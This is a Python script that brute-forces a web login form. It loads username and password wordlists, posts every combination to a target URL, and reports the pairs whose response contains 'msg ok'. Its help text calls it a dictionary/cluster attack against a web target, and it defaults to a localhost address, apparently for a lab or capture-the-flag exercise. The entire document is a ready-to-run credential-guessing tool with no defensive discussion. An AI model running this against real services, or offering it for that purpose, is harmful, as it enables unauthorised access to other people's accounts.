import requests, argparse

def load(path, lower=False):
    with open(path, 'r', encoding='utf-8') as f:
        return [line.strip().lower() if lower else line.strip() for line in f if line.strip()]

def run(args):
    unames = load(args.usernames, lower=True)
    pwords = load(args.passwords, lower=False)
    combos = len(unames) * len(pwords)

    print(f'[+] Starting : Loaded {len(unames)} usernames, {len(pwords)} passwords : {combos} combinations')

    successful, total = [], 0

    with requests.Session() as session:
        for u in unames:
            print(f'[%] Testing username {u!r}')
            for p in pwords:
                total += 1
                result = process(session, args.url, u, p)
                if result is None:
                    print(f'[!] Request failed, is the target up?')
                    continue
                if result:
                    hit = f'{u}:{p}'
                    successful.append(hit)
                    print(f'[*] Login successful: {hit}')

    print(f'\n[!] Finished : {len(successful)} hits out of {total} attempts\n')

    for i in successful:
        print(f'>\t{i}')
    print('\n')

def process(session, url, uname, pword):
    try:
        r = session.post(url, data={"username": uname, "password": pword}, allow_redirects=False)
    except requests.RequestException:
        return None
    return "msg ok" in r.text

def main():
    ap = argparse.ArgumentParser(description='Simple login dictionary/cluster attack against a web target')
    ap.add_argument('--url', default='http://localhost:8080', help='Attack surface')
    ap.add_argument('--usernames', default='usernames.txt')
    ap.add_argument('--passwords', default='passwords.txt')
    run(ap.parse_args())

main()